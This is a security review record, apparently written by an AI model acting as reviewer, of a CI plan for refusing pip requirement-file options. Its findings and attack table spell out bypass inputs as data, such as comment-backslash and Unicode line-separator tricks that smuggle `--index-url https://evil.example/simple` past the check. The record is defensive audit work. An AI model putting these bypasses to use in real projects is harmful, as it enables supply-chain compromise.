# Security pass: CAPABILITY-SPEC-CS1B-PLAN revision 1.2.0

**Verdict: REQUEST CHANGES** (12 numbered findings, SR-1 to SR-12; SR-1 and SR-2 break the refusal step that the plan says closes SEC6-1).

## Record identity

| Field | Value |
| --- | --- |
| Role | Security Reviewer (`AGENTS.md`, Agent Roles; Review Manifest of the plan, seq 3) |
| Model | `claude-haiku-5-5` (Haiku 5.5) |
| Session | Not confirmed from inside this session. The linked-session list shows `cs1b-security-pass` = `local_7e64169e-30f0-4f5f-a024-acf07b0d4d19`; this record does not verify that it is this session |
| Date | 2026-10-22 |
| Frozen head | `23a2af8af230773befa9375bdd2e9278a0b7df7a` (`git rev-parse HEAD`, VERIFIED) |
| Branch | Reviewed on local `claude/fervent-dijkstra-feef50` at that SHA. `origin/docs/cs1b-lean-plan` is at the same SHA (`git ls-remote`, VERIFIED) |
| Plan blob | `e0aed3f82ab1519b811dff819d740648a8de94ec` (`docs/plans/capability-spec-cs1b-plan.md`, VERIFIED with `git ls-tree`) |
| Registry blob | `1cf40d4f2893033bf78e91842bc85b49b6c74846` (`docs/plans/capability-spec-cs1b-plan-id-registry.yaml`) |
| Independence | Fresh session. Took part in no earlier pass for this packet, authored no part of revisions 1.0.0 to 1.2.0, and did not rely on the Tier 2 records or on any other reviewer's summary. The earlier security pass covered revision 1.1.0 (`d6c66c96`, denylist) and is not relied on for the allowlist text |
| Repository changes | None to repository content. This record is the only file added |

Labels follow `AGENTS.md` Section 1. VERIFIED means observed here, by reading the file, by running a command or by a read-only GitHub read. DOCUMENTED means taken from a vendor document. ASSUMED means not checked.

## Scope and method

- Read: `AGENTS.md` (Agent Roles, Sections 4, 12, 14, Section 1 labels); `docs/plan-and-phase-standard.md` Section 7 (adversarial review, including: a material finding needs a reproducible failure scenario; records bind identity, session, packet hash and candidate SHA); the whole plan at `23a2af8a`; `.github/workflows/ci.yml`; `.github/scripts/classify-ci-changes.sh`; `.github/CODEOWNERS`; `scripts/requirements-lint.txt`; `scripts/requirements-plan-tests.txt`; `scripts/validate-plan-standard-v5.py`; the imports of the four governance validators; `docs/verification/units.yaml` (state count).
- Ran (outside the repository, in a scratch folder, not committed): pip 25.2's own `preprocess` (`pip/_internal/req/req_file.py`, lines 173–181 and 495–535) against 23 requirement-file variants, compared with candidate refusal rules. Interpreter: Python 3.11.9, run with `-I`. CI uses Python 3.12 (`ci.yml` line 62); its pip version is not pinned by the plan (see SR-1, open item O-1).
- Read-only GitHub read: branch protection of `main` (`gh api .../branches/main/protection`).
- Not run: the D.CSB.1 refusal step, the new test, C10, the classifier patterns and any D.CSB.2 validator change, because none of them exists at `23a2af8a` (VERIFIED by reading the tree).

## Findings

Each finding states a reproducible failure scenario, as the standard requires.

**SR-1 (High). The refusal rule as written lets a comment line ending in a backslash hide an option line.**
- Plan text: D.CSB.1(a), "physical lines joined at a backslash continuation; then a comment removed". The text has no exception for comment lines.
- Scenario: `scripts/requirements-lint.txt` contains the two lines `# note \` and `--index-url https://evil.example/simple`, then `pyyaml==6.0.2`. pip 25.2 does not join a line that matches its `COMMENT_RE` (`(^|\s+)#.*$`), so the option is a separate logical line and is applied (`pip_logical` output: `['--index-url https://evil.example/simple', 'pyyaml==6.0.2']`). A refusal that joins every line ending in `\` makes one comment of the two lines and passes. Confirmed for both a plain and an indented (`  # note \`) comment, with split on `\n` and with split on `splitlines()` (attacks A1, A2).
- Fix (planner, D.CSB.1(a)): either refuse any file that contains a backslash at all (none of the two real files does; VERIFIED by `grep`, 0 matches), or copy pip's exact join rule, including the comment exception and `strip("\\")`, and test it against pip's own output. The first is simpler and does not depend on pip's version.

**SR-2 (High). The refusal must split lines the way pip splits them, and the plan does not say how.**
- pip splits with `str.splitlines()` (`req_file.py` line 178). That also splits at form feed, vertical tab, file separator, group separator, record separator, NEL, U+2028 and U+2029, and at CR. A refusal that splits only at `\n` sees one line where pip sees two.
- Scenario: `# x<U+000C>--index-url https://evil.example/simple`. pip: option applied. A refusal split at `\n` removes everything after `#` (the comment regex matches `\s` and `.`) and passes (attacks A3 to A7: U+000C, U+2028, U+001C, U+000B, U+0085). A refusal that calls `splitlines()` refuses them all.
- Scenario with CR (A8): `# x<CR>--index-url ...`. pip splits at CR (run). A byte-mode read split at `\n` passes it (run). A text-mode read turns CR into a newline, so the refusal would see the option (inferred from Python's universal newlines, not run). The plan must say which reader is used.
- Fix: split with `str.splitlines()`, state that the reader is text mode with the same decoding pip uses (`auto_decode`), or refuse any file that contains a character that `splitlines()` treats as a boundary.

**SR-3 (Medium). The allowlist checks the form of a pin, not which package is pinned. SEC6-1 is not closed by it.**
- The regex accepts any project name with any version (for example `example-other==1.0.0`; read from the plan's regex, VERIFIED by reading). Hash options are refused by design (plan Section 9, `--hash` fails), so the files cannot be hash-pinned. A pull request can therefore replace `pyyaml` with another PyPI project, at a pinned version, and pass the refusal.
- Scenario: a pull request changes `scripts/requirements-plan-tests.txt` from `pytest==8.3.4` to a different project's name at any version. The refusal passes. The package is pinned but not the one the owner reviewed.
- This risk exists today, is not caused by revision 1.2.0, and is not an index-choice risk. Plan Section 11 and SEC6-1 describe only index choice, so the closure statement "addressed" is overstated.
- Fix: an owner decision. Either accept the residual in an acceptance row (SEC6-1 closure condition), or have the refusal compare each name and version with an expected list stored where a pull request cannot change it without owner review. The second makes version bumps owner-reviewed too.

**SR-4 (Medium). The owner-merge hold (OD-3, O101 item 3) does not cover the files that control how pytest loads the catalog test.**
- The hold covers `docs/capabilities/` and `tests/test_capability_catalog.py` only. `-I` stops the current directory and the script directory from entering `sys.path`. It does not stop pytest from reading `conftest.py` files, `pytest.ini`, `pyproject.toml`, `setup.cfg` or `tox.ini`, or from importing `tests/__init__.py` or any `*.pth` / `sitecustomize.py` file in site-packages (DOCUMENTED: pytest's conftest and configuration documentation; not run in this pass).
- No such file exists at `23a2af8a` (VERIFIED: `git ls-tree` of the root and of `tests/` shows none).
- Scenario: a pull request adds `tests/conftest.py` that patches the strict loader (L1) to accept duplicate keys. That file is not covered by the hold, so an agent can merge it alone, with no catalog change. Every later catalog pull request still goes to the owner, but the required check `Fast validations` passes for a catalog that L1 would refuse. The check stays green and nothing signals the change.
- Fix: extend the hold, and the `plan` classifier patterns, to every file that can change how the test runs: any `conftest.py`, `pytest.ini`, `pyproject.toml`, `setup.cfg`, `tox.ini`, `tests/__init__.py`, `*.pth`, `sitecustomize.py`, `usercustomize.py`, and `scripts/requirements-plan-tests.txt`. Add an adversarial test that changes each one and expects the hold text to name it.

**SR-5 (Medium). A changed packet that cites a transition row skips the map requirement, and the citation is not checked.**
- Plan Section 8.3, M2: a changed packet whose declared version is not the active one fails unless its `Standard version` value cites a recorded transition row. The check "reads only that citation". Citation format and existence are not defined.
- Plan Section 8.3, M3: the map is required only for "a packet that declares the active version".
- Scenario: a materially revised packet keeps `Standard version | 5.0.0 (O1)`. M2 passes because a citation exists. M3 does not apply because the packet does not declare 6.0.0. The packet is materially revised and has no map, which Section 12 requires. `O1` is not a real row and the lint does not check.
- Fix: M3 applies to every changed packet that is not a typo fix allowed by a named transition row, and the citation must match a defined pattern and exist as a row in `docs/evidence/gate-ledger.md` that names the packet. Owner item P2-3 (fail-closed scope) is the decision point; this finding adds the map exemption to it.

**SR-6 (Medium). A closure record set by an ordinary change makes dependents `READY`, and the build check reads the same false record.**
- The plan (Section 15, last closure row) accepts that a unit set `CLOSED` in `docs/verification/units.yaml` with a `closure*.md` file makes its dependents `READY`. The map cannot tell a true closure from a false one, and the plan says Preflight rechecks the same closure record.
- VERIFIED: `units.yaml` has 102 `state` fields. `docs/verification/` is not covered by the OD-3 hold (plan Section 2), and branch protection on `main` requires no approval (see below), so an agent can merge this change.
- Scenario: an agent PR sets one unit to `CLOSED` and adds `docs/evidence/unit-M/closure.md`. The catalog test passes (it does not check closure), the map shows dependents `READY`, and Preflight's closure check reads the same file.
- Fix: owner decision (owner item O-6), before D.CSB.1 merges. Either extend the hold to `docs/verification/units.yaml` and `docs/evidence/unit-*/closure*.md`, or show a mechanical anchor (for example the VR-1 registry's anchors, if they cover closure records; NOT VERIFIED in this pass).

**SR-7 (Low). Existing governance steps run without `-I`, so a third-party module can shadow a library they import. D.CSB.2 edits those validators.**
- VERIFIED (`ci.yml`): line 221 `python3 -m pytest` and lines 231, 235, 246 to 248 run without `-I`. `python3 -m pytest` puts the current directory on `sys.path`. `python3 scripts/x.py` puts `scripts/` first.
- `check_no_stdlib_shadow` (`validate-plan-standard-v5.py`, VERIFIED) scans `.`, `scripts/` and `tests/` for stdlib names, and fails the job. So a stdlib shadow fails closed. It does not check third-party names (`yaml`, `jsonschema`, `pytest`). The four governance validators import only stdlib modules (VERIFIED by reading their imports). The test file `tests/test_ingestion_classification_schemas.py` is in the same step and is not checked here.
- Scenario: a pull request adds `tests/yaml.py`. The existing step `python3 -m pytest` imports it in any test that imports `yaml`. C10 covers only the new test.
- Fix: decide before D.CSB.2 (owner item O-4). The plan defers `-I` for these steps as Info (P2-26, T2-27); D.CSB.2 changes three of the same validators, so the decision should come first.

**SR-8 (Low). Two install paths in the same job sit outside the refusal and are not pinned.**
- VERIFIED (`ci.yml`): line 162 `pip install --disable-pip-version-check yamllint` (no pin) and line 167 `pip install -r ansible/requirements-python.txt`. Both run in `Fast validations` before the plan steps. The refusal covers only the two named files.
- Scenario: a pull request adds `--index-url` to `ansible/requirements-python.txt`. The install reads the file with no refusal.
- Blast radius, from VERIFIED facts: the workflow sets `permissions: contents: read` (`ci.yml` lines 17 to 18), and `ci.yml` references no secret except in a test file name (line 105). So this path gives no secret or write access. It is still a gap in a control the plan calls a refusal.
- Fix: state in SEC6-1 that the refusal covers two files only, and record the Ansible and yamllint paths as a follow-up (owner item O-5).

**SR-9 (Low). Packet detection can be evaded by dropping one heading and renaming the version key, and it is ambiguous with two version rows.**
- Plan M0: a file is a packet if it has a `Standard version` row (found by key) or all sixteen headings. A file with neither is "not a packet" and is not checked. The plan does not say whether the key match is case-sensitive, or what happens with two version rows.
- VERIFIED: the current `scripts/lint-plan-template.py` line 143 detects the row by the exact text `| Standard version |`, so a renamed row is already invisible to the canonical checks; the plan's M1 is the fix.
- Scenario: a new packet under `docs/plans/` renames the row to `Standard-version` and omits one numbered heading. It is neither, so no map and no version check runs.
- Fix: every added file under `docs/plans/` is a packet by path (fail with `NOT_A_PACKET` if it lacks the key and the headings); exactly one version row is required (fail `VERSION_ROW_AMBIGUOUS` otherwise); the key match is defined as case-sensitive or case-insensitive, and tested both ways.

**SR-10 (Low). The activation drops the hash pin of the 4.0.0 archive, and the plan gives the archive check in a different hash function.**
- VERIFIED: `validate-plan-standard-v5.py` has one `archive` pin (`a79aa368...`, the 4.0.0 archive) and one archive path (lines 20 and 30). D.CSB.2 moves the archive path to the 5.0.0 archive. The 4.0.0 archive would then keep no hash pin, while `lint-plan-template.py` still lists it in `ARCHIVED_STANDARDS` (line 53).
- The plan's EG.CSB.2 checks the 5.0.0 archive against git blob `8169dcd...`. The validator checks SHA-256 of the file bytes. The plan does not give the SHA-256.
- Fix: pin each archived standard by SHA-256 (a path-to-hash map) so the 4.0.0 pin stays; record the 5.0.0 SHA-256 in `eg2-activation-review.md` and check it against the validator pin.

**SR-11 (Low). The strict loader's duplicate-key check, as the plan describes it, misses duplicate NaN keys. No test vector covers it.**
- Plan L1: duplicate detection "compares the constructed key". A naive check `key in seen` misses NaN: two `float('nan')` objects are not equal and do not collide in a set (VERIFIED in pure Python 3.11: `b in seen` is False after `seen.add(a)`). PyYAML was not installed in the local Python, so this was not run through PyYAML (ASSUMED that PyYAML builds a fresh NaN object per `.nan` key, which is the usual behavior).
- Scenario: a catalog mapping with `.nan: 1` and `.nan: 2` passes L1 if the key check is `in`. C1 (closed schema) rejects an unknown key, which limits the effect to mappings that accept free keys.
- Fix: add vectors V17 (duplicate `.nan`), V18 (`1` and `1.0`, and `0x1` and `1`) and V19 (two YAML documents), and require the key check to compare with `==` and handle NaN explicitly.

**SR-12 (Low). Attack E2 cannot run as the plan describes, and the C10 path comparison is not specified.**
- The refusal is an inline CI step (VERIFIED: no step exists at `23a2af8a`). E2 requires running eight variants "before any install". The plan does not say how: extracting the `run:` block, or a file the variants can be passed to. Without that, the E2 result cannot be reproduced.
- C10 says the yaml module is "outside the repository root". The plan does not say whether the comparison uses resolved paths and path components, or a string prefix. A string prefix can confuse `repo` with `repo-x`.
- Fix: put the refusal logic in a file that E2 can call with each variant and that the new test imports; state the comparison with `Path.resolve()` and `is_relative_to()`; have C10 also assert `sys.flags.safe_path` is true (VERIFIED: `python -I` sets it).

## Attacks tried, with results

| ID | Control | Attack (input or change) | Result | Finding |
| --- | --- | --- | --- | --- |
| A1 | D.CSB.1(a) refusal | `# note \` then `--index-url ...`, split on `\n` | pip applies the option. Plan-literal rule passes it. **Bypass** | SR-1 |
| A2 | D.CSB.1(a) refusal | `  # note \` (indented) then option | Same as A1. **Bypass** | SR-1 |
| A3 | D.CSB.1(a) refusal | `# x<U+000C>--index-url ...` | pip applies the option. `\n` split passes it (**bypass**); `splitlines()` refuses it | SR-2 |
| A4 | D.CSB.1(a) refusal | `# x<U+2028>--index-url ...` | Same as A3 | SR-2 |
| A5 | D.CSB.1(a) refusal | `# x<U+001C>--index-url ...` | Same as A3 | SR-2 |
| A6 | D.CSB.1(a) refusal | `# x<U+000B>--index-url ...` | Same as A3 | SR-2 |
| A7 | D.CSB.1(a) refusal | `# x<U+0085>--index-url ...` | Same as A3 | SR-2 |
| A8 | D.CSB.1(a) refusal | `# x<CR>--index-url ...` | pip applies the option (run). `\n` split on bytes: passes (**bypass**, run). Text-mode read: inferred to refuse from Python's universal newlines (not run) | SR-2 |
| A9 | D.CSB.1(a) refusal | `pyyaml==6.0.2<U+000C>--index-url ...` | pip applies the option. Both split rules refuse it | blocked |
| A10 | D.CSB.1(a) refusal | `pyyaml==6.0.2 \` then `--index-url ...` | pip applies the option. Refused by both rules | blocked |
| A11 | D.CSB.1(a) refusal | `pyyaml==6.0.2 \` then `    --hash=sha256:abc` | pip applies the hash option. Refused | blocked |
| A12 | D.CSB.1(a) refusal | `pyyaml==6.0.2 \ ` (space after backslash) then option | pip treats the backslash as text and applies the option. Refused by both rules | blocked |
| A13 | D.CSB.1(a) refusal | `pyyaml==6.0.2 # c \` then option | pip ignores the option (comment). Refused or passed, no pip effect | no bypass |
| A14 | D.CSB.1(a) refusal | `pyyaml==6.0.2\\` (double backslash) then option | pip joins it into one malformed requirement; no option applied | no bypass |
| A15 | D.CSB.1(a) refusal | `<TAB>--no-index` | pip applies the option. Refused (leading `-`) | blocked |
| A16 | D.CSB.1(a) refusal | `pyyaml==6.0.2<TAB>#c` | pip reads one requirement. Accepted; no pip effect | no bypass |
| A17 | D.CSB.1(a) refusal | `\--index-url ...` (leading backslash) | pip reads a malformed requirement. Refused | blocked |
| A18 | D.CSB.1(a) refusal | `pyyaml @ https://...` (direct reference) | Refused by the allowlist (no `@`) | blocked |
| A19 | D.CSB.1(a) refusal | `pyyaml==6.0.2 ; python_version > '0'` (marker) | Refused (no `;`) | blocked |
| A20 | D.CSB.1(a) refusal | `pyyaml==${EVIL}` (environment variable) | Refused (no `$`) | blocked |
| A21 | D.CSB.1(a) refusal | UTF-8 BOM before `pyyaml==6.0.2`, and U+00A0 before an option | Refused (fail closed). A UTF-16 file was **not** tested | blocked (UTF-16 open) |
| A22 | D.CSB.1(a) refusal | Pin `example-other==1.0.0` in place of `pyyaml==6.0.2` | Passes the regex. Pip installs the other project | SR-3 |
| A23 | D.CSB.1(a) refusal | Change a plan requirement to a different project name | Passes. Owner review is the only control | SR-3 |
| A24 | D.CSB.1(a) refusal | Option in `ansible/requirements-python.txt` or unpinned `yamllint` | Outside the refusal; the install runs before the plan steps | SR-8 |
| A25 | D.CSB.1(a) refusal | Install in a job with no `needs: fast-validation` | Every job in `ci.yml` that installs `scripts/requirements-lint.txt` declares it (grep, lines 258 to 609) | blocked (verified) |
| A26 | D.CSB.1(a) refusal | Remove the refusal step in a later pull request | Only the owner's merge of a `.github/workflows/` change stops it, which is a text rule (`AGENTS.md`); branch protection does not require review (below) | residual, O-2 |
| A27 | D.CSB.1(b) `-I` test | `python -I` from a root-level `yaml.py` | `safe_path` is True; the current directory and the script directory are not on `sys.path` (VERIFIED) | blocked |
| A28 | D.CSB.1(b) `-I` test | `tests/yaml.py` or a root `conftest.py` | `tests/` is inserted by pytest (DOCUMENTED, not run). C10 would fail (fail closed). A root `conftest.py` is not covered by the hold | SR-4 |
| A29 | D.CSB.1(b) `-I` test | `pytest.ini` or `pyproject.toml` added by a pull request | Not in the hold; read by pytest (DOCUMENTED) | SR-4 |
| A30 | D.CSB.1 | Stdlib shadow in `scripts/`, `tests/` or root (for example `json.py`) | `check_no_stdlib_shadow` fails the job (VERIFIED by reading) | blocked |
| A31 | D.CSB.1 | Third-party shadow (`yaml.py`) for the existing steps | Not checked by any step; the existing steps run without `-I` | SR-7 |
| A32 | D.CSB.1 L1 | Duplicate `.nan` keys with a naive `in` check | Accepted: the set check is False for two NaN objects (VERIFIED in pure Python). PyYAML not run | SR-11 |
| A33 | D.CSB.1 L1 | `yes` and `true` as keys | Same constructed key; caught if compared by value (AT-24). Not run | blocked (ASSUMED) |
| A34 | D.CSB.1 classifier | A catalog-only pull request (`docs/capabilities/x.yaml`) | Not in the plan class at `23a2af8a`; the three patterns are not built yet, so the test would not run. Planned patterns cover it | not yet built |
| A35 | D.CSB.1 classifier | `docs/verification/units.yaml` change | Same as A34; the planned pattern covers it | not yet built |
| A36 | D.CSB.2 M1 | Version row renamed to `Standard-version` and one heading dropped | Not a packet; no checks run | SR-9 |
| A37 | D.CSB.2 M1 | Two `Standard version` rows | Plan does not say which counts | SR-9 |
| A38 | D.CSB.2 M2 | Changed packet `5.0.0 (O1)`, `O999` or any token | Passes the citation check; existence not checked | SR-5 |
| A39 | D.CSB.2 M2/M3 | Materially revised packet declaring 5.0.0 with a citation | No map is required, because M3 applies only to the active version | SR-5 |
| A40 | D.CSB.2 M3 | Heading inside a fenced block or an HTML comment | Plan removes both before the check: blocked (ASSUMED that the builder implements the text) | blocked (ASSUMED) |
| A41 | D.CSB.2 pins | Hash-only pin of the standard, template, profile, 4.0.0 archive or activation row in a file outside the activation set | `git grep -F` on the five digests: found only in `scripts/check-build-phase-adapters.py` and `scripts/validate-plan-standard-v5.py`, both in the set (VERIFIED) | blocked for `23a2af8a` |
| A42 | D.CSB.2 archive | Activation drops the 4.0.0 hash pin | Pin dict has one archive key (VERIFIED) | SR-10 |
| A43 | D.CSB.2 archive | Copy of the 5.0.0 archive at another path | Plan: fails `ARCHIVE_PATH`. Not built; the current `ARCHIVED_STANDARDS` is path-based (VERIFIED) | not built |
| A44 | Hold (OD-3 / O101 item 3) | Catalog change with its test, merged by an agent | Branch protection on `main` requires 0 approvals and no code-owner review (`gh api`, VERIFIED). The hold is text only | O-2 |
| A45 | Hold (OD-3) | Closure forged in `units.yaml` plus a closure file | Not in any hold; both the map and Preflight read it | SR-6 |
| A46 | Closure residual | Map shows dependents `READY` after a forged closure | Plan accepts it in Section 15; not mitigated by any tool | SR-6 |
| A47 | Activation completeness | Standard named without its version number | The text grep in plan Section 3.1 excludes such hits, and the plan asks the reviewer to repeat the grep; not repeated here | open (O-7) |

## Checked and held (no finding)

- The two real requirement files pass the physical-line rule and the text rules, and pip reads no option from either (run, VERIFIED). Neither contains a backslash or a non-ASCII byte (`grep`, 0 matches).
- Ordering: the refusal, if placed before "Install pinned lint dependencies" as the plan says, runs before every install of the two files in the job. Every other job that installs `scripts/requirements-lint.txt` declares `needs: fast-validation` (VERIFIED, grep of `ci.yml`).
- Permissions: the workflow sets `contents: read` and no job raises it (VERIFIED, `ci.yml` lines 17 to 18). No job references a secret (`ci.yml` line 105 names a test file only).
- `-I` for the new test: `sys.flags.safe_path` is True and the working directory is not on `sys.path` (VERIFIED).
- Hash pins of the 5.0.0 standard, template, profile, the 4.0.0 archive and the activation row appear in no file outside the activation set (VERIFIED for `23a2af8a`).
- Branch protection on `main` (read-only `gh api`, VERIFIED): `required_approving_review_count` 0; `require_code_owner_reviews` false; `enforce_admins` true; required status checks include `Fast validations`. The OD-3 hold therefore rests on the agent following the text, which the plan already states.

## Assessment of SEC6-1 (for the owner)

The plan rates the install-path threat High. The blast radius shown above is smaller: `Fast validations` holds read-only permission and no secret, and it already runs Python from the pull request's head (`scripts/*.py`, `tests/*.py`). An index injection therefore gives a pull request no capability it does not already have in that job. This does not make SR-1 or SR-2 acceptable: the plan says the refusal closes the threat, and it does not. The owner should re-rate SEC6-1 after the fixes, and record the residual (SR-3, SR-8) in an acceptance row if accepted.

## Open items for the owner

- **O-1.** Pip version on the CI runner. The join rule was tested on pip 25.2 and Python 3.11, not on the CI's Python 3.12 pip, and older pips are not checked (ASSUMED the rule is unchanged). Record the pip version in `eg1-catalog-test.md` and re-run A1 to A8 on it.
- **O-2.** The hold (OD-3, O101 item 3) is text only: `main` requires no approval and no code-owner review. Decide whether to accept that, or to turn on code-owner review for `docs/capabilities/` before D.CSB.1 merges.
- **O-3.** SR-3: accept the package-substitution residual in an acceptance row, or require an expected-name list.
- **O-4.** SR-7: `-I` for the existing `python3` steps, before D.CSB.2 merges (P2-26).
- **O-5.** SR-8: the Ansible and yamllint install paths, as a follow-up with an owner row.
- **O-6.** SR-6: extend the hold to `docs/verification/units.yaml` and closure files, or name the mechanical control. Needed before D.CSB.1 merges.
- **O-7.** SR-9 and A47: the packet-detection rules and the activation grep, which the reviewer must repeat at the D.CSB.2 base.
- **O-8.** SR-5: the M2 citation rule and whether M3 covers citing packets (P2-3 is the decision point).
- **O-9.** The planner's Review Manifest: this pass covers `23a2af8a` (revision 1.2.0), not `d6c66c96`. The planner should record it under seq 3 with this record's path, and should not treat the earlier pass as covering the allowlist.

## Next step

The planner revises the D.CSB.1(a) text for SR-1 and SR-2 (refuse any backslash; split with `splitlines()`; add A1 to A8 as E2 variants), and adds SR-3 to SR-12 as findings in the next review record. A fresh Tier 2 review and a fresh security pass then re-check the revised head. D.CSB.1 cannot merge until SR-1 and SR-2 are closed and O-6 is decided.

Recap of what this record does not show: no CI step was built or run; E1, E2, C10, the classifier change and every D.CSB.2 validator change are unverified; PyYAML behavior and the UTF-16 file case were not run.
